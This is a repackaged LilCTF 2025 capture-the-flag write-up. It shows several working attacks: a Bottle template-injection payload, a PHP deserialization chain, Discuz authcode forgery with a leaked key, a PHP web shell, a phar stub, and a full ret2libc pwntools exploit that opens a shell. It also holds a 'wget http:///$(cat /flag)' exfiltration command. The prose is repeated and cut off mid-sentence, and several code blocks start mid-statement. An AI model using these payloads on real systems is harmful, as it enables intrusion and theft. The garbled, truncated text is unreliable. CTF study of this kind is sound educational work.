# LilCTF-2025 Writeup by Phrinky

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95B0E3805AA167FD`
> Repository: Lil-House/LilCTF-2025
> Original path: players-writeup/Phrinky/README.md
> Source: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/Phrinky/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** LilCTF 2025
**Difficulty:** 

## Description

看到 RCE 部分代码: 其中调用的 check_time_api 函数: 定义的默认 time_api: 可猜测此处需要修改 time_api 来通过 2066 年的检测。 而修改 time_api 需要 admin 权限: 审阅代码可发现重置密码的生成 Reset Token 逻辑部分使用了 UUID-8，并且自定义了参数，猜测这部分可能存在漏洞: 翻阅 Python 文档可知道 uuid.uuid8() 函数在 Python 3.14 引入，在调试的时候需要使用 Python 3.14: 再对 Python 源码的实现进行审阅: 不难发现 UUID-8 的生成依赖 random 库，且使用的全局 Random 状态。 再看到题目代码: 通过 /server_info 路由可获取到 SERVER_START_TIME: 且 admin 具有 is_admin 权限: 确定可利用此处漏洞对 admin 用户密码进行重置。 对于 SERVER_START_TIME 的获取需要登录（但不需要管理员权限），所以先需要注册个普通用户进行获取: 获取得 SERVER_START_TIME 后可对 admin 用户进行重置: 使用 Python 3.14 并复制相应生成逻辑可得到 Reset Token: 使用该 Token 即可重置 admin 密码: 可进入 管理员设置 界面修改时间 API: 此时可以使用自己的服务器或其他公共服务提供以下 JSON: 打开 执行命令 界面可确认修改成功: 此时执行 wget http:///$(cat /flag) 即可获得 Flag: 最后得到

## Concept

看到 RCE 部分代码: 其中调用的 check_time_api 函数: 定义的默认 time_api: 可猜测此处需要修改 time_api 来通过 2066 年的检测。 而修改 time_api 需要 admin 权限: 审阅代码可发现重置密码的生成 Reset Token 逻辑部分使用了 UUID-8，并且自定义了参数，猜测这部分可能存在漏洞: 翻阅 Python 文档可知道 uuid.uuid8() 函数在 Python 3.14 引入，在调试的时候需要使用 Python 3.14: 再对 Python 源码的实现进行审阅: 不难发现 UUID-8 的生成依赖 random 库，且使用的全局 Random 状态。 再看到题目代码: 通过 /server_info 路由可获取到 SERVER_START_TIME: 且 admin 具有 is_admin 权限: 确定可利用此处漏洞对 admin 用户密码进行重置。 对于 SERVER_START_TIME 的获取需要登录（但不需要管理员权限），所以先需要注册个普通用户进行获取: 获取得 SERVER_START_TIME 后可对 admin 用户进行重置: 使用 Python 3.14 并复制相应生成逻辑可得到 Reset Token: 使用该 Token 即可重置 admin 密码: 可进入 管理员设置 界面修改时间 API: 此时可以使用自己的服务器或其他公共服务提供以下 JSON: 打开 执行命令 界面可确认修改成功: 此时执行 wget http:///$(cat /flag) 即可获得 Flag: 最后得到

## Objective

Reproduce the documented solution for LilCTF-2025 Writeup by Phrinky and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Ekko_note
- ez_bottle
- Your Uns3r
- 我曾有一份工作

## Tools

curl, wget, python, pwntools, gdb, strings, file, zsteg, john, cyberchef, radare2, jadx

## Phases

### analysis: Ekko_note

看到 RCE 部分代码: 其中调用的 check_time_api 函数: 定义的默认 time_api: 可猜测此处需要修改 time_api 来通过 2066 年的检测。 而修改 time_api 需要 admin 权限: 审阅代码可发现重置密码的生成 Reset Token 逻辑部分使用了 UUID-8，并且自定义了参数，猜测这部分可能存在漏洞: 翻阅 Python 文档可知道 uuid.uuid8() 函数在 Python 3.14 引入，在调试的时候需要使用 Python 3.14: 再对 Python 源码的实现进行审阅: 不难发现 UUID-8 的生成依赖 random 库，且使用的全局 Random 状态。 再看到题目代码: 通过 /server_info 路由可获取到 SERVER_START_TIME: 且 admin 具有 is_admin 权限: 确定可利用此处漏洞对 admin 用户密码进行重置。 对于 SERVER_START_TIME 的获取需要登录（但不需要管理员权限），所以先需要注册个普通用户进行获取: 获取得 SERVER_START_TIME 后可

**Expected:** {"date": "2067-01-01T00:00:00"}

### analysis: ez_bottle

审阅代码可得知 /view// 路由存在模板注入风险: 且存在以下关键词黑名单: 看到上传函数，虽然接受的是压缩包，但是非法路径和符号链接都被受到了限制: 可确认只能使用模板注入。 查看 Bottle 文档 *Embedded Python Code* 部分: 可确认 % 符号不受黑名单限制，可构造不包含黑名单关键字的单行 Python 代码即可: 将以上代码打包至 Zip 档案包上传即可: 访问相应路径即可获得 Flag: 得到 Flag 为: <REDACTED_FLAG>

```python
% assert False, locals()["\137\137builtins\137\137"]["ope""n"]("/flag").read()
```

### analysis: Your Uns3r

看到代码: 不难发现：传入的 user 参数会经过反序列化，且检测是否同时包含 admin 和 Access":，User 实例在 Destruct 的时候会检测 username 是否为 admin（弱比较，可以传入 0 绕过检查），如果条件为真则反序列化且要求反序列化结果为 Access 实例并调用其 getToken() 成员函数并对其进行 include。 可大致猜测此处利用 LFI (Local File Include) 漏洞获得 Flag，构造 Access->prefix 为 /，Access->suffix 为 /../flag，最后拼接出字符串 /lilctf/../flag，PHP 会自动解析路径为 /flag。 但是注意到最后有个异常抛出，可以通过试验发现 PHP5 (PHP7 以上会调用) 在抛出异常后不会调用 destruct 销毁对象: 经检测题目环境为 PHP5: 所以此处需要构造一个需要被 GC 立即回收的对象，下面将会构造一个 Array，利用反序列化特性，将 User 对象写入到 Array 的第一个索引，再将 null 值再次写入到 Array

```php
prefix = $prefix;
    	$this->suffix = $suffix;
    }
}

$access = new Access("/", "/../flag");

$user = new User();
$user->username = 0;
$user->value = serialize($access);

$ser = serialize(array($user, NULL));
$ser = str_replace('i:1;N;}', 'i:0;N;}', $ser); // 将最后的 null 索引修改成 0
echo urlencode($ser);
```

### analysis: 我曾有一份工作

根据题目提示: 下面将使用 dirsearch 进行扫描，通过备份一词猜测会有个 Tar 或者 Zip 之类的档案包。 由于 Discuz 会在不存在的界面返回 index.php 的内容，为了减少搜索成功结果，将会在 dirsearch 时过滤掉字符串 论坛 - Powered by Discuz!。 结合上述想法可使用以下指令进行搜索: 可扫描到有 www.zip 档案包: 打开后可以看到是 Discuz X! 的源码，可以直接看到 config 目录下，猜测存在有敏感数据泄漏: 通过日期和名称可以看出来下面的是源码所分发的默认配置，而上面的是服务器所使用的配置: 打开上面两个文件配置，可以看到两个比较显眼的 Key authkey 和 UC_KEY: 通过搜索引擎可以搜索到 authkey 的利用方法: 搜索出来的基本都是针对于邮箱验证的接口进行利用，但是看到网上给出相应片段的代码: 再看到源码包给出来的相应片段（位于文件 source/include/misc/misc_emailcheck.php）: 不难发现新版本的 Discuz X! 增加了额外的在数据库存储相应的验证字

```bash
dirsearch -u http://[ENDPOINT] --exclude-text="论坛 -  Powered by Discuz!" -e php,html,htm,zip,tar,gz -a
```

### analysis: 我曾有一份工作 (command 2)

根据题目提示: 下面将使用 dirsearch 进行扫描，通过备份一词猜测会有个 Tar 或者 Zip 之类的档案包。 由于 Discuz 会在不存在的界面返回 index.php 的内容，为了减少搜索成功结果，将会在 dirsearch 时过滤掉字符串 论坛 - Powered by Discuz!。 结合上述想法可使用以下指令进行搜索: 可扫描到有 www.zip 档案包: 打开后可以看到是 Discuz X! 的源码，可以直接看到 config 目录下，猜测存在有敏感数据泄漏: 通过日期和名称可以看出来下面的是源码所分发的默认配置，而上面的是服务器所使用的配置: 打开上面两个文件配置，可以看到两个比较显眼的 Key authkey 和 UC_KEY: 通过搜索引擎可以搜索到 authkey 的利用方法: 搜索出来的基本都是针对于邮箱验证的接口进行利用，但是看到网上给出相应片段的代码: 再看到源码包给出来的相应片段（位于文件 source/include/misc/misc_emailcheck.php）: 不难发现新版本的 Discuz X! 增加了额外的在数据库存储相应的验证字

```bash
find . -type f -name "*.php" -exec grep -H "authcode" {} \;
```

### analysis: 我曾有一份工作 (command 3)

根据题目提示: 下面将使用 dirsearch 进行扫描，通过备份一词猜测会有个 Tar 或者 Zip 之类的档案包。 由于 Discuz 会在不存在的界面返回 index.php 的内容，为了减少搜索成功结果，将会在 dirsearch 时过滤掉字符串 论坛 - Powered by Discuz!。 结合上述想法可使用以下指令进行搜索: 可扫描到有 www.zip 档案包: 打开后可以看到是 Discuz X! 的源码，可以直接看到 config 目录下，猜测存在有敏感数据泄漏: 通过日期和名称可以看出来下面的是源码所分发的默认配置，而上面的是服务器所使用的配置: 打开上面两个文件配置，可以看到两个比较显眼的 Key authkey 和 UC_KEY: 通过搜索引擎可以搜索到 authkey 的利用方法: 搜索出来的基本都是针对于邮箱验证的接口进行利用，但是看到网上给出相应片段的代码: 再看到源码包给出来的相应片段（位于文件 source/include/misc/misc_emailcheck.php）: 不难发现新版本的 Discuz X! 增加了额外的在数据库存储相应的验证字

```php
0) && substr($result, 10, 16) === substr(md5(substr($result, 26).$keyb), 0, 16)) {
			return substr($result, 26);
		} else {
				return '';
			}
	} else {
		return $keyc.str_replace('=', '', base64_encode($result));
	}

}

$UC_KEY = 'N8ear1n0q4s646UeZeod130eLdlbqfs1BbRd447eq866gaUdmek7v2D9r9EeS6vb';
$params = "time=".time()."&method=export";
$code = _authcode($params, 'ENCODE', $UC_KEY);

echo $code."\n";
parse_str(_authcode($code, 'DECODE', $UC_KEY), $get);
echo var_dump($get);
```

### analysis: php_jail_is_my_cry

看到题目描述的说明: 再看到源代码: 不难发现这边是利用的 curl 对文件进行的获取。 但看到 php.ini 的 open_basedir 定义: 再看到 PHP 文档 对 curl_init 的说明: 会发现 curl 实际上不能使用 file Protocol 的，而这里使用了，说明了这里是利用了某个漏洞。 通过搜索引擎搜索可以发现 curl 是有个 Bypass 的 Issue 报告: 看到 Issuer 使用的 PHP 版本是 8.3.13，利用了下面选中部分的代码进行 Bypass: 而附件给出的 PHP 版本为 8.3.0，小于 Issuer 使用的 PHP 版本: 基本可以确定是使用了该代码进行绕过的: 补充代码到相应注释处即可开始本地调试。 看到源代码: 由于题目中提到了不出网，而在接受 url 参数的时候并没有使用上面所发现的漏洞进行绕过，所以基本确定 url 参数是不可用的。 而接受 down 参数的处理逻辑内有 LFI 漏洞，但是取了 basename，限定了 /tmp 目录，只能对上传的文件进行 include。 看到接受 file 参数时的逻辑，可以看到其

```php
curl_setopt($ch, CURLOPT_PROTOCOLS_STR, "all");
```

### analysis: php_jail_is_my_cry (command 2)

看到题目描述的说明: 再看到源代码: 不难发现这边是利用的 curl 对文件进行的获取。 但看到 php.ini 的 open_basedir 定义: 再看到 PHP 文档 对 curl_init 的说明: 会发现 curl 实际上不能使用 file Protocol 的，而这里使用了，说明了这里是利用了某个漏洞。 通过搜索引擎搜索可以发现 curl 是有个 Bypass 的 Issue 报告: 看到 Issuer 使用的 PHP 版本是 8.3.13，利用了下面选中部分的代码进行 Bypass: 而附件给出的 PHP 版本为 8.3.0，小于 Issuer 使用的 PHP 版本: 基本可以确定是使用了该代码进行绕过的: 补充代码到相应注释处即可开始本地调试。 看到源代码: 由于题目中提到了不出网，而在接受 url 参数的时候并没有使用上面所发现的漏洞进行绕过，所以基本确定 url 参数是不可用的。 而接受 down 参数的处理逻辑内有 LFI 漏洞，但是取了 basename，限定了 /tmp 目录，只能对上传的文件进行 include。 看到接受 file 参数时的逻辑，可以看到其

```php
compressFiles(Phar::GZ);
$p->startBuffering();
$p['syaro.txt'] = 'suki!';
$p->setStub(
'// code here.
__HALT_COMPILER();'
);
$p->stopBuffering();

$fp = gzopen("exp.phar.gz", 'w9');
gzwrite($fp, file_get_contents("exp.phar"));
gzclose($fp);
```

### analysis: php_jail_is_my_cry (command 3)

看到题目描述的说明: 再看到源代码: 不难发现这边是利用的 curl 对文件进行的获取。 但看到 php.ini 的 open_basedir 定义: 再看到 PHP 文档 对 curl_init 的说明: 会发现 curl 实际上不能使用 file Protocol 的，而这里使用了，说明了这里是利用了某个漏洞。 通过搜索引擎搜索可以发现 curl 是有个 Bypass 的 Issue 报告: 看到 Issuer 使用的 PHP 版本是 8.3.13，利用了下面选中部分的代码进行 Bypass: 而附件给出的 PHP 版本为 8.3.0，小于 Issuer 使用的 PHP 版本: 基本可以确定是使用了该代码进行绕过的: 补充代码到相应注释处即可开始本地调试。 看到源代码: 由于题目中提到了不出网，而在接受 url 参数的时候并没有使用上面所发现的漏洞进行绕过，所以基本确定 url 参数是不可用的。 而接受 down 参数的处理逻辑内有 LFI 漏洞，但是取了 basename，限定了 /tmp 目录，只能对上传的文件进行 include。 看到接受 file 参数时的逻辑，可以看到其

```php
<?php
if (isset($_POST["include"])) {
    include $_POST["include"];
}

if (isset($_POST["download"])) {
    $ch = curl_init("file://". $_POST["download"]);
    curl_setopt($ch, CURLOPT_PROTOCOLS_STR, "all");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $data = curl_exec($ch);
    curl_close($ch);
    echo $data;
}

if (isset($_POST["content"]) && isset($_POST["path"])) {
    $content = $_POST["content"];
    if ($_POST["base64"]) {
    	$content = base64_decode($content);
    }
    file_put_contents($_POST["path"], $_POST["content"]);
}
```

### analysis: v我50(R)MB

阅读题意可得知文件信息改了，但是文件并没有更新: 可猜测此处对应 HTTP Header 的 Content-Length 信息受到了修改，导致数据信息截断，而实际上服务器在发送至相应大小之后并没有停止发送，而是仍在发送文件。 通过 Developer Tools 找到图片路径 /api/file/download/72ddc765-caf6-43e3-941e-eeddf924f8df: 可利用 curl 忽略 Content-Length 接收文件: 可发现接收的大小符合题目预期的 1MB，也能看到图片能正常打开: 得到 Flag 为: <REDACTED_FLAG>

```bash
curl --output flag.png --ignore-content-length http:///api/file/download/72ddc765-caf6-43e3-941e-eeddf924f8df
```

### analysis: 提前放出附件

~~经典线下赛提前放出加密大附件压缩包，可能还有百度网盘元素加持，不妨碍大家想要拆拆包。~~ 使用 John 字典爆破无果，选用 bkcrack 明文攻击。 不难看到 Zip 档案包内有个 flag.tar 文件: 猜测 flag.tar 内部存着 flag.txt 文件，可以写一个 flag.txt 文件打包成 flag.tar 查看文件头，利用文件头进行明文攻击。 执行以下指令生成文件头: 随后执行 bkcrack -C [ZIP_PATH] -c flag.tar -p header.bin 即可爆破出密钥 945815e7 4e7a2163 e46b8f88: 随后执行 bkcrack -C [ZIP_PATH] -c flag.tar -k 945815e7 4e7a2163 e46b8f88 -d flag.tar 即可解压出 flag.tar，解出 flag.tar 即可获得 Flag: 得到 Flag 为: <REDACTED_FLAG>

```bash
echo -n "<REDACTED_FLAG>" > flag.txt
tar -cf flag.tar flag.txt
head -c 16 flag.tar > header.bin
```

### analysis: 签到

使用反编译器反编译可看到 read 函数调用处存在 Stack Arbitrary Write 风险: 对 Stack 进行分析，可确定 buf 到 retaddr 之间的空间大小为 0x78。 且题目给出 libc.so 附件，可通过 ret2libc 调用 system("/bin/sh") 获得 Shell (此处借用了 reHex Ninja 的代码 进行修改): 执行脚本输入 cat /flag 即可获得 Flag: 可得到 Flag 为: <REDACTED_FLAG>

```python
import pwn

p = pwn.remote("", )

pwn.context(os='linux', arch='amd64')

elf = pwn.ELF("./pwn")
libc = pwn.ELF("./libc.so.6")

pwn.info("Stage 1, leak puts addr")
p.recvuntil(b"What's your name?\n")

# prepare payload
fill = b'A' * 0x78
rop = pwn.ROP(elf)
rop.call(elf.plt["puts"], [elf.got["puts"]])
rop.call(elf.symbols["main"])
payload = b"".join([fill, rop.chain()])

p.sendline(payload)

# extract leaked puts address
raw_data = p.recvuntil(b'\n')
raw_data = raw_data.strip()  # \
raw_data = raw_data[-6:]     # - skip unnecesary data

leaked_puts = raw_data.ljust(8, b'\x00') # fill missing bytes with zeroes
leaked_puts = pwn.u64(leaked_puts)
pwn.success(f'Leaked puts: {leaked_puts:x}')

pwn.info("Stage 2, ret2shell")
# calculate offset, base address of the libc in the memory
libc.address = leaked_puts - libc.symbols['puts']

# prepare the final payload
rop = pwn.ROP(libc)
rop.call(rop.find_gadget(['ret']))
rop.call(libc.symbols['system'], [next(libc.search(b"/bin/sh\x00"))])
payload = b"".join([fill, rop.chain()])

p.sendline(payload)
pwn.success("Have fun!")
p.interactive()
```

## Source

- Repository: `Lil-House/LilCTF-2025`
- Path: `players-writeup/Phrinky/README.md`
- Commit: `edc97b93dfd2835a3de33409556141894865a0f8`
- URL: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/Phrinky/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
